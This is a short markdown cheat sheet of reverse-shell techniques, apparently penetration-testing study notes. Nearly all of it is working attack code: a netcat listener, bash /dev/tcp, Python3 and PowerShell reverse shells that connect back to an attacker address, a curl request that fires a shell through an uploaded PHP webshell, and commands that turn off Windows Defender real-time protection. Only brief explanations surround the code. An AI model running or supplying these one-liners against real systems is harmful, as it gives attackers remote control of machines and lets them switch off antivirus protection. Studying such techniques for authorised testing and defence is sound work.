# Reverse Shells

## What is a Reverse Shell?
A reverse shell occurs when the target machine connects back to the 
attacker rather than the attacker connecting to the target. This is 
useful because firewall egress (outbound) rules are nearly always 
more permissive than ingress (inbound) rules, making it easier to 
establish a connection.

## Bash Reverse Shell (Linux)

### Setup nc listener on Kali:
```bash
nc -nlvp 4449
```

### On target run:
```bash
bash -i >& /dev/tcp/<attacker-ip>/4449 0>&1
```

## Webshell Triggered Reverse Shell
Trigger via curl using an uploaded PHP webshell:
```bash
curl "http://<target>/upload/jake_shell.php?cmd=bash+-i+>%26+/dev/tcp/<attacker-ip>/4449+0>%261"
```

## Python3 Reverse Shell
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<attacker-ip>",4449));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("bash")'
```

## Windows PowerShell Reverse Shell

### Disable Windows Defender first (run PowerShell as Administrator):
```powershell
Set-MpPreference -DisableRealtimeMonitoring $true
```

### Then run from cmd.exe:
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('<attacker-ip>',4449);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes,0,$bytes.length)) -ne 0){$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1 | Out-String);$sendback2=$sendback+'PS '+(pwd).Path+'> ';$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

## Disabling Windows Defender
Windows Defender will block reverse shell payloads by default.
To disable real-time monitoring:
```powershell
# Must run as Administrator
Set-MpPreference -DisableRealtimeMonitoring $true

# To re-enable after testing
Set-MpPreference -DisableRealtimeMonitoring $false
```

## Reflection
Reverse shells are a fundamental technique in penetration testing.
The key advantage over bind shells is that outbound connections are
rarely blocked by firewalls. 


## Reference
- [HackTricks Windows Shells][(https://book.hacktricks.xyz/shells/shells/windows](https://hacktricks.wiki/en/generic-hacking/reverse-shells/full-ttys.html#reversessh))